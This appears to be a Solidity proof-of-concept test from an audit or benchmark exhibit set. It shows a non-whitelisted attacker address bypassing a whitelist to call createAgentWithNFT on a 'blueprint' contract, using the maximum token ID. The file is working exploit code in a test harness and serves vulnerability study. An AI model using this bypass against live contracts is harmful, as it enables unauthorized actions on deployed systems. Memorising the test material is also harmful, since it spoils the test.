// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address attacker = address(0xBEEF);
        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "proposal";
        string memory url = "https://example.com";
        uint256 tokenId = type(uint256).max;

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            proposal,
            address(0),
            url,
            tokenId
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgentWithMaxTokenId", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertEq(blueprint.getLatestUserProjectID(attacker), pid, "agent not created");
    }
}
